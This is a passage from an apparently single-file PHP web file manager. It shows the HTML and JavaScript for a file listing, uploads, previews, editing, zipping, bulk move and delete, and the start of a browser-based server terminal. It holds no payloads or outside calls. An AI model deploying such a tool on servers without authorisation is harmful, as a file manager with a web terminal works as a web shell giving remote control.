        <input type="file" name="files[]" id="fileInput" multiple hidden>
        <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
    </form>

    <div class="dropzone" id="dropzone">
        <?php echo icon('upload',25) ?>
        <div style="margin-top:10px"><strong>Drop files here to upload</strong></div>
        <p>or click to browse &middot; multiple files supported</p>
        <div class="progress" id="progress"><div class="progress-bar" id="progressBar"></div></div>
    </div>

    <table>
        <thead>
            <tr>
                <th class="cell-check"><input type="checkbox" class="pick" id="pickAll" title="Select all"></th>
                <th class="sortable" data-sort="name">NAME <span class="sort-ind">&#8597;</span></th>
                <th class="sortable hide-mobile" data-sort="size">SIZE <span class="sort-ind">&#8597;</span></th>
                <th class="sortable hide-mobile" data-sort="type">TYPE <span class="sort-ind">&#8597;</span></th>
                <th class="sortable hide-mobile" data-sort="time">MODIFIED <span class="sort-ind">&#8597;</span></th>
                <th style="text-align:right">ACTIONS</th>
            </tr>
        </thead>

        <tbody id="fileTable">

        <?php if ($dir !== ''): ?>
        <tr class="row-back">
            <td colspan="6">
                <a class="file-name" href="?dir=<?php echo urlencode(dirname($dir) === '.' ? '' : dirname($dir)) ?>">
                    <div class="file-icon folder"><?php echo icon('back') ?></div>
                    <span>..</span>
                </a>
            </td>
        </tr>
        <?php endif; ?>

        <?php foreach ($folders as $item): ?>
        <?php $full = $path . '/' . $item; ?>
        <tr class="row-item" data-kind="folder" data-name="<?php echo fm_h(strtolower($item)) ?>" data-size="0" data-time="<?php echo (int)@filemtime($full) ?>" data-type="folder" data-file="<?php echo fm_h($item) ?>">
            <td class="cell-check"><input class="pick" type="checkbox" form="bulkForm" name="items[]" value="<?php echo fm_h($item) ?>"></td>
            <td class="cell-name">
                <a href="?dir=<?php echo urlencode(trim($dir . '/' . $item, '/')) ?>" class="file-name">
                    <div class="file-icon folder"><?php echo icon('folder') ?></div>
                    <?php echo fm_h($item) ?>
                </a>
            </td>
            <td class="muted hide-mobile">&mdash;</td>
            <td class="muted hide-mobile">Folder</td>
            <td class="muted hide-mobile nowrap"><?php echo date('d M Y H:i', (int)@filemtime($full)) ?></td>
            <td>
                <div class="row-actions">
                    <button class="icon-btn" type="button" title="Rename" onclick='renameItem(<?php echo fm_h(json_encode($item)) ?>)'><?php echo icon('rename',16) ?></button>
                    <form method="post" onsubmit='return confirm(<?php echo fm_h(json_encode("Hapus folder $item?")) ?>)'>
                        <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
                        <input type="hidden" name="file" value="<?php echo fm_h($item) ?>">
                        <button class="icon-btn delete" name="delete" title="Delete"><?php echo icon('trash',16) ?></button>
                    </form>
                </div>
            </td>
        </tr>
        <?php endforeach; ?>

        <?php foreach ($files as $item): ?>
        <?php
            $full  = $path . '/' . $item;
            $ext   = strtolower(pathinfo($item, PATHINFO_EXTENSION));
            $color = isset($extensionColors[$ext]) ? $extensionColors[$ext] : 'gray';
            $isText = in_array($ext, $textExt, true);
            $canPreview = in_array($ext, $previewExt, true);
            $editUrl = '?dir=' . urlencode($dir) . '&edit=' . urlencode($item);
        ?>
        <tr class="row-item" data-kind="file" data-name="<?php echo fm_h(strtolower($item)) ?>" data-size="<?php echo (int)@filesize($full) ?>" data-time="<?php echo (int)@filemtime($full) ?>" data-type="<?php echo fm_h($ext !== '' ? $ext : 'file') ?>" data-file="<?php echo fm_h($item) ?>" data-ext="<?php echo fm_h($ext) ?>">
            <td class="cell-check"><input class="pick" type="checkbox" form="bulkForm" name="items[]" value="<?php echo fm_h($item) ?>"></td>
            <td class="cell-name">
                <div class="file-name">
                    <div class="file-icon <?php echo $color ?>"><?php echo icon('file') ?></div>
                    <?php if ($isText): ?>
                        <a href="<?php echo $editUrl ?>"><?php echo fm_h($item) ?></a>
                    <?php elseif ($canPreview): ?>
                        <a href="#" onclick="previewRow(this); return false;"><?php echo fm_h($item) ?></a>
                    <?php else: ?>
                        <a href="?dir=<?php echo urlencode($dir) ?>&download=<?php echo urlencode($item) ?>"><?php echo fm_h($item) ?></a>
                    <?php endif; ?>
                </div>
            </td>
            <td class="muted hide-mobile nowrap"><?php echo sizeFormat((int)@filesize($full)) ?></td>
            <td class="muted hide-mobile"><?php echo fm_h($ext !== '' ? strtoupper($ext) : 'FILE') ?></td>
            <td class="muted hide-mobile nowrap"><?php echo date('d M Y H:i', (int)@filemtime($full)) ?></td>
            <td>
                <div class="row-actions">
                    <?php if ($canPreview || $isText): ?>
                    <button class="icon-btn" type="button" title="Preview" onclick="previewRow(this)"><?php echo icon('eye',16) ?></button>
                    <?php endif; ?>
                    <a class="icon-btn" title="Edit" href="<?php echo $editUrl ?>"><?php echo icon('edit',16) ?></a>
                    <button class="icon-btn" type="button" title="Rename" onclick='renameItem(<?php echo fm_h(json_encode($item)) ?>)'><?php echo icon('rename',16) ?></button>
                    <a class="icon-btn" title="Download" href="?dir=<?php echo urlencode($dir) ?>&download=<?php echo urlencode($item) ?>"><?php echo icon('download',16) ?></a>
                    <?php if ($ext === 'zip'): ?>
                    <form method="post" onsubmit='return confirm(<?php echo fm_h(json_encode("Extract $item ke folder baru?")) ?>)'>
                        <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
                        <input type="hidden" name="unzip" value="<?php echo fm_h($item) ?>">
                        <button class="icon-btn" title="Unzip"><?php echo icon('unzip',16) ?></button>
                    </form>
                    <?php endif; ?>
                    <form method="post" onsubmit='return confirm(<?php echo fm_h(json_encode("Hapus $item?")) ?>)'>
                        <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
                        <input type="hidden" name="file" value="<?php echo fm_h($item) ?>">
                        <button class="icon-btn delete" name="delete" title="Delete"><?php echo icon('trash',16) ?></button>
                    </form>
                </div>
            </td>
        </tr>
        <?php endforeach; ?>

        <?php if (!$folders && !$files): ?>
        <tr class="row-empty">
            <td colspan="6">
                <div class="empty">
                    <div class="empty-icon"><?php echo icon('folder',35) ?></div>
                    <strong>This folder is empty</strong>
                    Nothing here yet. Upload a file or create one.
                </div>
            </td>
        </tr>
        <?php endif; ?>

        </tbody>
    </table>

    <div class="no-results" id="noResults">No files match your search.</div>

    <form method="post" id="bulkForm" style="display:none">
        <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
        <input type="hidden" name="act" value="">
        <input type="hidden" name="target" value="">
    </form>
</div>

<div class="bulkbar" id="bulkbar">
    <b><span id="pickCount">0</span> selected</b>
    <button class="btn sm" type="button" onclick="openBulkZip()"><?php echo icon('zip',14) ?> Zip</button>
    <button class="btn sm" type="button" onclick="openBulkMove('copy')"><?php echo icon('copy',14) ?> Copy</button>
    <button class="btn sm" type="button" onclick="openBulkMove('move')"><?php echo icon('move',14) ?> Move</button>
    <button class="btn sm danger" type="button" onclick="runBulk('delete')"><?php echo icon('trash',14) ?> Delete</button>
    <button class="btn sm" type="button" onclick="clearPicks()"><?php echo icon('close',14) ?></button>
</div>

<?php endif; ?>

</div>
</div>
</div>

<!-- CREATE FOLDER -->
<div class="modal" id="folderModal">
    <div class="modal-box">
        <h3>Create New Folder</h3>
        <form method="post">
            <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
            <input class="field" name="folder" placeholder="Folder name" required autofocus>
            <div class="modal-actions">
                <button type="button" class="btn" onclick="closeModal('folderModal')">Cancel</button>
                <button class="btn primary" name="mkdir">Create Folder</button>
            </div>
        </form>
    </div>
</div>

<!-- CREATE FILE -->
<div class="modal" id="fileModal">
    <div class="modal-box">
        <h3>Create New File</h3>
        <form method="post">
            <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
            <input class="field" name="filename" placeholder="example.php" required autofocus>
            <div class="modal-actions">
                <button type="button" class="btn" onclick="closeModal('fileModal')">Cancel</button>
                <button class="btn primary" name="mkfile">Create File</button>
            </div>
        </form>
    </div>
</div>

<!-- RENAME -->
<div class="modal" id="renameModal">
    <div class="modal-box">
        <h3>Rename Item</h3>
        <form method="post">
            <input type="hidden" name="dir" value="<?php echo fm_h($dir) ?>">
            <input type="hidden" name="old" id="renameOld">
            <input class="field" name="new" id="renameNew" placeholder="New name" required>
            <div class="modal-actions">
                <button type="button" class="btn" onclick="closeModal('renameModal')">Cancel</button>
                <button class="btn primary" name="rename">Save Changes</button>
            </div>
        </form>
    </div>
</div>

<!-- BULK COPY / MOVE -->
<div class="modal" id="bulkModal">
    <div class="modal-box">
        <h3 id="bulkTitle">Copy to folder</h3>
        <form method="post" onsubmit="return submitBulkTarget(event)">
            <input class="field" id="bulkTarget" placeholder="backup" required>
            <div class="hint">Path relatif dari root, contoh: <code>backup</code> atau <code>sub/folder</code></div>
            <div class="modal-actions">
                <button type="button" class="btn" onclick="closeModal('bulkModal')">Cancel</button>
                <button class="btn primary" type="submit" id="bulkSubmit">Copy</button>
            </div>
        </form>
    </div>
</div>

<!-- ZIP -->
<div class="modal" id="zipModal">
    <div class="modal-box">
        <h3>Create Zip Archive</h3>
        <form method="post" onsubmit="return submitBulkZip(event)">
            <input class="field" id="zipName" value="archive.zip" placeholder="archive.zip" required>
            <div class="hint">Zip dibuat di folder saat ini dari item terpilih.</div>
            <div class="modal-actions">
                <button type="button" class="btn" onclick="closeModal('zipModal')">Cancel</button>
                <button class="btn primary" type="submit">Create Zip</button>
            </div>
        </form>
    </div>
</div>

<!-- PREVIEW -->
<div class="modal" id="previewModal">
    <div class="modal-box wide">
        <h3 id="previewTitle">Preview</h3>
        <div class="preview-body" id="previewBody"></div>
        <div class="modal-actions">
            <a class="btn" id="previewOpen" href="#" target="_blank" rel="noopener"><?php echo icon('download',15) ?> Open</a>
            <a class="btn" id="previewEdit" href="#"><?php echo icon('edit',15) ?> Edit</a>
            <button type="button" class="btn primary" onclick="closeModal('previewModal')">Close</button>
        </div>
    </div>
</div>

<div class="drag-overlay" id="dragOverlay">Drop files to upload</div>

<div class="toasts" id="toasts"></div>

<script>
const DIR = <?php echo fm_js($dir) ?>;
const PREVIEW_EXT = <?php echo fm_js($previewExt) ?>;
const TEXT_EXT = <?php echo fm_js($textExt) ?>;

/* storage aman: browser yang memblokir localStorage/sessionStorage tidak
   boleh membuat seluruh script error */
function fmLocalGet(key) {
    try { return window.localStorage.getItem(key); } catch (e) { return null; }
}
function fmLocalSet(key, value) {
    try { window.localStorage.setItem(key, value); } catch (e) {}
}
function fmSessionGet(key) {
    try { return window.sessionStorage.getItem(key); } catch (e) { return null; }
}
function fmSessionSet(key, value) {
    try { window.sessionStorage.setItem(key, value); } catch (e) {}
}

function openModal(id) {
    document.getElementById(id)?.classList.add('show');
}

function closeModal(id) {
    document.getElementById(id)?.classList.remove('show');
}

document.querySelectorAll('.modal').forEach(modal => {
    modal.addEventListener('click', e => {
        if (e.target === modal) modal.classList.remove('show');
    });
});

function toast(message, type = 'ok') {
    const box = document.getElementById('toasts');
    if (!box) return;

    const el = document.createElement('div');
    el.className = 'toast ' + type;
    el.textContent = message;
    box.appendChild(el);

    setTimeout(() => {
        el.style.transition = 'opacity .2s, transform .2s';
        el.style.opacity = '0';
        el.style.transform = 'translateY(6px)';
        setTimeout(() => el.remove(), 220);
    }, 3200);
}

/* ---------- theme ---------- */
function applyTheme(theme) {
    document.body.classList.toggle('light', theme === 'light');
    fmLocalSet('fm-theme', theme);
    const btn = document.getElementById('themeBtn');
    if (btn) btn.innerHTML = theme === 'light'
        ? '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M21 12.8A9 9 0 1 1 11.2 3a7 7 0 0 0 9.8 9.8z"/></svg>'
        : '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><circle cx="12" cy="12" r="4"/><path d="M12 2v2m0 16v2M4.9 4.9l1.4 1.4m11.4 11.4 1.4 1.4M2 12h2m16 0h2M4.9 19.1l1.4-1.4m11.4-11.4 1.4-1.4"/></svg>';
}

function toggleTheme() {
    applyTheme(document.body.classList.contains('light') ? 'dark' : 'light');
}

applyTheme(new URLSearchParams(location.search).get('theme') || fmLocalGet('fm-theme') || 'dark');

/* ---------- view ---------- */
function applyView(view) {
    document.getElementById('panel')?.classList.toggle('grid-view', view === 'grid');
    fmLocalSet('fm-view', view);

    const btn = document.getElementById('viewBtn');
    if (btn) btn.innerHTML = view === 'grid'
        ? '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><path d="M8 6h13M8 12h13M8 18h13M3 6h.01M3 12h.01M3 18h.01"/></svg>'
        : '<svg width="17" height="17" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.7" stroke-linecap="round" stroke-linejoin="round"><rect x="3" y="3" width="7" height="7" rx="1"/><rect x="14" y="3" width="7" height="7" rx="1"/><rect x="3" y="14" width="7" height="7" rx="1"/><rect x="14" y="14" width="7" height="7" rx="1"/></svg>';
}

function toggleView() {
    applyView(document.getElementById('panel')?.classList.contains('grid-view') ? 'list' : 'grid');
}

applyView(new URLSearchParams(location.search).get('view') || fmLocalGet('fm-view') || 'list');

/* ---------- search ---------- */
const searchInput = document.getElementById('search');
const noResults = document.getElementById('noResults');

function visibleRows() {
    return [...document.querySelectorAll('#fileTable .row-item')].filter(r => r.style.display !== 'none');
}

function filterRows() {
    const query = (searchInput?.value || '').toLowerCase().trim();
    let visible = 0;

    document.querySelectorAll('#fileTable .row-item').forEach(row => {
        const match = !query || row.dataset.name.includes(query);
        row.style.display = match ? '' : 'none';
        if (match) visible++;
    });

    if (noResults) noResults.style.display = query && visible === 0 ? 'block' : 'none';
}

searchInput?.addEventListener('input', filterRows);

/* ---------- sort ---------- */
let sortState = { key: '', dir: 1 };

document.querySelectorAll('th.sortable').forEach(th => {
    th.addEventListener('click', () => sortRows(th.dataset.sort));
});

function sortRows(key) {
    const tbody = document.getElementById('fileTable');
    if (!tbody) return;

    sortState.dir = sortState.key === key ? -sortState.dir : 1;
    sortState.key = key;

    const rows = [...tbody.querySelectorAll('.row-item')];
    const value = row => {
        if (key === 'name') return row.dataset.name;
        if (key === 'size') return parseInt(row.dataset.size || '0', 10);
        if (key === 'time') return parseInt(row.dataset.time || '0', 10);
        return row.dataset.type || '';
    };

    rows.sort((a, b) => {
        const kind = (a.dataset.kind === 'folder' ? 0 : 1) - (b.dataset.kind === 'folder' ? 0 : 1);
        if (kind !== 0) return kind;

        const av = value(a), bv = value(b);
        if (av === bv) return 0;
        return (av > bv ? 1 : -1) * sortState.dir;
    });

    rows.forEach(row => tbody.appendChild(row));

    document.querySelectorAll('th.sortable').forEach(th => {
        const ind = th.querySelector('.sort-ind');
        if (!ind) return;
        ind.textContent = th.dataset.sort === key ? (sortState.dir === 1 ? '\u2191' : '\u2193') : '\u2197';
    });
}

/* ---------- selection ---------- */
const pickAll = document.getElementById('pickAll');
const bulkbar = document.getElementById('bulkbar');

function picks() {
    return [...document.querySelectorAll('#fileTable .pick:checked')];
}

function syncSelection() {
    const count = picks().length;
    const total = document.querySelectorAll('#fileTable .pick').length;

    if (bulkbar) bulkbar.classList.toggle('show', count > 0);
    const counter = document.getElementById('pickCount');
    if (counter) counter.textContent = count;
    if (pickAll) {
        pickAll.checked = count > 0 && count === total;
        pickAll.indeterminate = count > 0 && count < total;
    }
}

document.querySelectorAll('#fileTable .pick').forEach(cb => cb.addEventListener('change', syncSelection));
pickAll?.addEventListener('change', () => {
    document.querySelectorAll('#fileTable .pick').forEach(cb => cb.checked = pickAll.checked);
    syncSelection();
});

function clearPicks() {
    document.querySelectorAll('#fileTable .pick').forEach(cb => cb.checked = false);
    syncSelection();
}

function runBulk(act, target = '') {
    const selected = picks();
    if (!selected.length) { toast('Pilih item dulu', 'error'); return; }

    if (act === 'delete' && !confirm('Hapus ' + selected.length + ' item terpilih?')) return;

    const form = document.getElementById('bulkForm');
    form.elements.act.value = act;
    form.elements.target.value = target;
    form.submit();
}

let bulkMode = 'copy';

function openBulkMove(mode) {
    if (!picks().length) { toast('Pilih item dulu', 'error'); return; }
    bulkMode = mode;
    document.getElementById('bulkTitle').textContent = mode === 'move' ? 'Move to folder' : 'Copy to folder';
    document.getElementById('bulkSubmit').textContent = mode === 'move' ? 'Move' : 'Copy';
    document.getElementById('bulkTarget').value = '';
    openModal('bulkModal');
    setTimeout(() => document.getElementById('bulkTarget')?.focus(), 80);
}

function submitBulkTarget(e) {
    e.preventDefault();
    const target = document.getElementById('bulkTarget').value.trim();
    if (!target) return false;
    closeModal('bulkModal');
    runBulk(bulkMode, target);
    return false;
}

function openBulkZip() {
    if (!picks().length) { toast('Pilih item dulu', 'error'); return; }
    const name = document.getElementById('zipName');
    if (name) name.value = 'archive.zip';
    openModal('zipModal');
    setTimeout(() => name?.select(), 80);
}

function submitBulkZip(e) {
    e.preventDefault();
    const name = document.getElementById('zipName').value.trim();
    if (!name) return false;
    closeModal('zipModal');
    runBulk('zip', name);
    return false;
}

/* ---------- rename ---------- */
function renameItem(name) {
    document.getElementById('renameOld').value = name;
    const field = document.getElementById('renameNew');
    field.value = name;
    openModal('renameModal');
    setTimeout(() => field.select(), 100);
}

/* ---------- upload ---------- */
const dropzone = document.getElementById('dropzone');
const fileInput = document.getElementById('fileInput');
const progress = document.getElementById('progress');
const progressBar = document.getElementById('progressBar');
const dragOverlay = document.getElementById('dragOverlay');

function uploadFiles(files) {
    if (!files || !files.length) return;

    const data = new FormData();
    [...files].forEach(file => data.append('files[]', file));
    data.append('upload', '1');
    data.append('dir', DIR);

    const xhr = new XMLHttpRequest();
    xhr.open('POST', window.location.pathname, true);

    progress?.classList.add('show');
    if (progressBar) progressBar.style.width = '0%';

    xhr.upload.onprogress = ev => {
        if (ev.lengthComputable && progressBar) {
            progressBar.style.width = Math.round((ev.loaded / ev.total) * 100) + '%';
        }
    };

    xhr.onload = () => {
        if (xhr.status >= 200 && xhr.status < 400) {
            location.reload();
        } else {
            progress?.classList.remove('show');
            toast('Upload gagal (HTTP ' + xhr.status + ')', 'error');
        }
    };

    xhr.onerror = () => {
        progress?.classList.remove('show');
        toast('Upload gagal', 'error');
    };

    xhr.send(data);
}

fileInput?.addEventListener('change', function () {
    uploadFiles(this.files);
    this.value = '';
});

dropzone?.addEventListener('click', () => fileInput?.click());

let dragDepth = 0;

document.addEventListener('dragenter', e => {
    if (!fileInput || !e.dataTransfer?.types?.includes('Files')) return;
    dragDepth++;
    dragOverlay?.classList.add('show');
    dropzone?.classList.add('drag');
});

document.addEventListener('dragleave', e => {
    if (!fileInput || !e.dataTransfer?.types?.includes('Files')) return;
    dragDepth = Math.max(0, dragDepth - 1);
    if (dragDepth === 0) {
        dragOverlay?.classList.remove('show');
        dropzone?.classList.remove('drag');
    }
});

document.addEventListener('dragover', e => {
    if (!fileInput) return;
    e.preventDefault();
});

document.addEventListener('drop', e => {
    if (!fileInput) return;
    e.preventDefault();
    dragDepth = 0;
    dragOverlay?.classList.remove('show');
    dropzone?.classList.remove('drag');
    uploadFiles(e.dataTransfer.files);
});

/* ---------- preview ---------- */
function rawUrl(file) {
    return '?dir=' + encodeURIComponent(DIR) + '&raw=' + encodeURIComponent(file);
}

function previewRow(btn) {
    const row = btn.closest('tr');
    if (!row) return;

    const file = row.dataset.file;
    const ext = (row.dataset.ext || '').toLowerCase();
    const body = document.getElementById('previewBody');
    const title = document.getElementById('previewTitle');
    const open = document.getElementById('previewOpen');
    const edit = document.getElementById('previewEdit');

    title.textContent = file;
    body.innerHTML = '';

    if (['png','jpg','jpeg','gif','webp','svg','bmp','ico','avif'].includes(ext)) {
        const img = document.createElement('img');
        img.src = rawUrl(file);
        img.alt = file;
        body.appendChild(img);
    } else if (['mp4','webm','mov','m4v'].includes(ext)) {
        const video = document.createElement('video');
        video.src = rawUrl(file);
        video.controls = true;
        video.autoplay = true;
        body.appendChild(video);
    } else if (['mp3','wav','ogg','m4a','flac'].includes(ext)) {
        const audio = document.createElement('audio');
        audio.src = rawUrl(file);
        audio.controls = true;
        body.appendChild(audio);
    } else if (ext === 'pdf') {
        const frame = document.createElement('iframe');
        frame.src = rawUrl(file);
        body.appendChild(frame);
    } else {
        const pre = document.createElement('pre');
        pre.textContent = 'Loading...';
        body.appendChild(pre);

        fetch(rawUrl(file))
            .then(res => res.text())
            .then(text => {
                const clipped = text.length > 120000 ? text.slice(0, 120000) + '\n\n... (truncated)' : text;
                pre.innerHTML = highlight(clipped, ext);
            })
            .catch(() => pre.textContent = 'Gagal memuat file');
    }

    open.href = rawUrl(file);
    edit.href = '?dir=' + encodeURIComponent(DIR) + '&edit=' + encodeURIComponent(file);
    edit.style.display = TEXT_EXT.includes(ext) ? '' : 'none';

    openModal('previewModal');
}

document.addEventListener('keydown', e => {
    if (e.key === 'Escape') {
        document.querySelectorAll('.modal.show').forEach(m => m.classList.remove('show'));
    }
});

/* ---------- syntax highlight ---------- */
function escHtml(s) {
    return s.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;');
}

function rulesFor(lang) {
    const str = /"(?:\\.|[^"\\\n])*"|'(?:\\.|[^'\\\n])*'|`(?:\\.|[^`\\])*`/;
    const num = /\b\d+(?:\.\d+)?\b/;
    const kw = /\b(?:abstract|and|array|as|async|await|bool|break|callable|case|catch|class|clone|const|continue|declare|default|delete|do|echo|elif|else|elseif|empty|enddeclare|endfor|endforeach|endif|endswitch|endwhile|enum|extends|false|final|finally|float|fn|for|foreach|from|function|global|goto|if|implements|import|in|include|include_once|instanceof|int|interface|isset|let|list|match|namespace|new|null|or|pass|print|private|protected|public|readonly|require|require_once|return|static|string|super|switch|this|throw|trait|true|try|typeof|unset|use|var|void|while|with|yield|def|None|True|False)\b/;
    const fn = /\b[A-Za-z_]\w*(?=\s*\()/;
    const tag = /<\/?[A-Za-z][^>\n]*>|<\?php|<\?=|\?>/;

    if (lang === 'php' || lang === 'phtml') {
        return [
            ['comment', /\/\*[\s\S]*?\*\/|\/\/[^\n]*|#[^\n]*/],
            ['string', str],
            ['tag', tag],
            ['var', /\$[A-Za-z_]\w*/],
            ['num', num],
            ['kw', kw],
            ['fn', fn],
        ];
    }

    if (['js', 'mjs', 'ts', 'tsx', 'jsx', 'json'].includes(lang)) {
        return [
            ['comment', /\/\*[\s\S]*?\*\/|\/\/[^\n]*/],
            ['string', str],
            ['num', num],
            ['kw', kw],
            ['fn', fn],
        ];
    }

    if (['html', 'htm', 'xml', 'svg'].includes(lang)) {
        return [
            ['comment', /<!--[\s\S]*?-->/],
            ['string', str],
            ['tag', tag],
        ];
    }

    if (['css', 'scss', 'sass', 'less'].includes(lang)) {
        return [
            ['comment', /\/\*[\s\S]*?\*\//],
            ['string', str],
            ['num', /\b\d+(?:\.\d+)?(?:px|em|rem|%|vh|vw|s|ms|deg|fr|pt)?\b/],
        ];
    }

    return [
        ['string', str],
        ['num', num],
        ['kw', kw],
        ['fn', fn],
    ];
}

function highlight(code, lang) {
    if (!code) return '';

    const rules = rulesFor(String(lang || '').toLowerCase());
    const master = new RegExp(rules.map(r => '(' + r[1].source + ')').join('|'), 'g');
    let out = '';
    let last = 0;
    let m;

    while ((m = master.exec(code))) {
        if (m[0] === '') { master.lastIndex++; continue; }
        if (m.index > last) out += escHtml(code.slice(last, m.index));

        let idx = 1;
        while (idx < m.length && m[idx] === undefined) idx++;

        const type = rules[idx - 1][0];
        out += '<span class="tok-' + type + '">' + escHtml(m[0]) + '</span>';
        last = m.index + m[0].length;
    }

    return out + escHtml(code.slice(last));
}

/* ---------- editor ---------- */
const ta = document.getElementById('code');

if (ta) {
    const editorBody = document.getElementById('editorBody');
    const hlEl = document.getElementById('hl');
    const hlCode = hlEl.querySelector('code');
    const gutter = document.getElementById('gutterInner');
    const head = document.getElementById('editorHead');
    const editForm = document.getElementById('editForm');
    const posEl = document.getElementById('cursorPos');
    const lang = (ta.dataset.lang || '').toLowerCase();
    const initial = ta.value;
    const maxHighlight = 300000;
    let dirty = false;

    function paint() {
        const code = ta.value;

        if (code.length > maxHighlight) {
            editorBody.classList.remove('hl-on');
            hlCode.textContent = code;
        } else {
            editorBody.classList.add('hl-on');
            hlCode.innerHTML = highlight(code, lang);
        }

        const lines = code.split('\n').length;
        const nums = [];
        for (let i = 1; i <= lines; i++) nums.push(i);
        gutter.textContent = nums.join('\n');

        updateFindCount();
        syncCursor();
    }

    function syncScroll() {
        hlEl.scrollTop = ta.scrollTop;
        hlEl.scrollLeft = ta.scrollLeft;
        gutter.style.transform = 'translateY(' + (-ta.scrollTop) + 'px)';
    }

    function syncCursor() {
        const before = ta.value.slice(0, ta.selectionStart);
        const line = before.split('\n').length;
        const col = before.length - before.lastIndexOf('\n');
        if (posEl) posEl.textContent = 'Ln ' + line + ', Col ' + col;
    }

    function markDirty() {
        const next = ta.value !== initial;
        if (next === dirty) return;
        dirty = next;
        head.classList.toggle('dirty', dirty);
        document.title = (dirty ? '\u25CF ' : '') + ta.dataset.name + ' \u2014 File Manager';
    }

    ta.addEventListener('input', () => { paint(); markDirty(); });
    ta.addEventListener('scroll', syncScroll);
    ['click', 'keyup', 'select', 'focus'].forEach(ev => ta.addEventListener(ev, syncCursor));

    ta.addEventListener('keydown', e => {
        if (e.key === 'Tab') {
            e.preventDefault();

            const start = ta.selectionStart;
            const end = ta.selectionEnd;
            const value = ta.value;

            if (start !== end && value.slice(start, end).includes('\n')) {
                const lineStart = value.lastIndexOf('\n', start - 1) + 1;
                const block = value.slice(lineStart, end);
                const changed = e.shiftKey
                    ? block.replace(/^ {1,4}/gm, '')
                    : block.replace(/^/gm, '    ');
                ta.setRangeText(changed, lineStart, end, 'select');
            } else if (e.shiftKey) {
                const lineStart = value.lastIndexOf('\n', start - 1) + 1;
                const indent = (value.slice(lineStart, start).match(/^ {1,4}/) || [''])[0];
                if (indent) ta.setRangeText('', lineStart, lineStart + indent.length, 'end');
            } else {
                ta.setRangeText('    ', start, end, 'end');
            }

            paint();
            markDirty();
        } else if (e.key === 'Enter' && !e.shiftKey) {
            const start = ta.selectionStart;
            const lineStart = ta.value.lastIndexOf('\n', start - 1) + 1;
            const indent = (ta.value.slice(lineStart, start).match(/^[ \t]*/) || [''])[0];

            if (indent) {
                e.preventDefault();
                ta.setRangeText('\n' + indent, start, ta.selectionEnd, 'end');
                paint();
                markDirty();
            }
        }
    });

    editForm.addEventListener('submit', () => { dirty = false; });
    window.addEventListener('beforeunload', e => {
        if (dirty) {
            e.preventDefault();
            e.returnValue = '';
        }
    });

    paint();
    syncScroll();
}

function toggleWrap() {
    document.getElementById('editorBody')?.classList.toggle('wrap');
}

function toggleFind(show) {
    const panel = document.getElementById('findPanel');
    if (!panel) return;

    const open = show === undefined ? !panel.classList.contains('show') : show;
    panel.classList.toggle('show', open);

    if (open) setTimeout(() => document.getElementById('findInput')?.focus(), 60);
    else ta?.focus();
}

function matchIndices(query) {
    const list = [];
    if (!ta || !query) return list;

    const hay = ta.value.toLowerCase();
    const needle = query.toLowerCase();
    let i = hay.indexOf(needle);

    while (i !== -1) {
        list.push(i);
        i = hay.indexOf(needle, i + Math.max(1, needle.length));
    }

    return list;
}

function updateFindCount() {
    const query = document.getElementById('findInput')?.value || '';
    const label = document.getElementById('findCount');
    if (!label) return;

    const count = matchIndices(query).length;
    label.textContent = query ? count + (count === 1 ? ' match' : ' matches') : '';
}

function findNext() {
    const query = document.getElementById('findInput')?.value;
    if (!ta || !query) return;

    const matches = matchIndices(query);
    if (!matches.length) { toast('Tidak ada yang cocok', 'error'); return; }

    const from = ta.selectionEnd;
    const next = matches.find(i => i >= from) ?? matches[0];

    ta.focus();
    ta.setSelectionRange(next, next + query.length);
    ta.scrollTop = Math.max(0, (ta.value.slice(0, next).split('\n').length - 6) * 21.45);
    syncCursorSafe();
}

function syncCursorSafe() {
    const posEl = document.getElementById('cursorPos');
    if (!ta || !posEl) return;
    const before = ta.value.slice(0, ta.selectionStart);
    posEl.textContent = 'Ln ' + before.split('\n').length + ', Col ' + (before.length - before.lastIndexOf('\n'));
}

function replaceOne() {
    const query = document.getElementById('findInput')?.value;
    const replacement = document.getElementById('replaceInput')?.value ?? '';
    if (!ta || !query) return;

    const selected = ta.value.slice(ta.selectionStart, ta.selectionEnd);
    if (selected.toLowerCase() === query.toLowerCase()) {
        ta.setRangeText(replacement, ta.selectionStart, ta.selectionEnd, 'end');
        ta.dispatchEvent(new Event('input'));
    }

    findNext();
}

function replaceAll() {
    const query = document.getElementById('findInput')?.value;
    const replacement = document.getElementById('replaceInput')?.value ?? '';
    if (!ta || !query) return;

    const safe = query.replace(/[.*+?^${}()|[\]\\]/g, '\\$&');
    const re = new RegExp(safe, 'gi');
    const count = (ta.value.match(re) || []).length;

    if (!count) { toast('Tidak ada yang cocok', 'error'); return; }

    ta.value = ta.value.replace(re, replacement);
    ta.dispatchEvent(new Event('input'));
    toast(count + ' penggantian');
}

document.getElementById('findInput')?.addEventListener('input', updateFindCount);

document.addEventListener('keydown', e => {
    const meta = e.metaKey || e.ctrlKey;
    if (!meta) return;

    if (e.key.toLowerCase() === 's' && ta) {
        e.preventDefault();
        const editForm = document.getElementById('editForm');
        if (editForm) {
            if (editForm.requestSubmit) editForm.requestSubmit();
            else editForm.submit();
        }
    }

    if (e.key.toLowerCase() === 'f' && ta) {
        e.preventDefault();
        toggleFind(true);
    }
});

/* ---------- terminal (multi) ---------- */
const termTabsEl = document.getElementById('termTabs');
const termLogHost = document.getElementById('termLog');
const termScreenEl = document.getElementById('termScreen');
const termInputEl = document.getElementById('termInput');
const termRunBtn = document.getElementById('termRun');

let termTabs = [];
let termActive = 0;
let termOnline = null;

const TERM_SESSION_KEY = 'fm-term-session:' + DIR;

function termSaveSession() {
    fmSessionSet(TERM_SESSION_KEY, JSON.stringify({
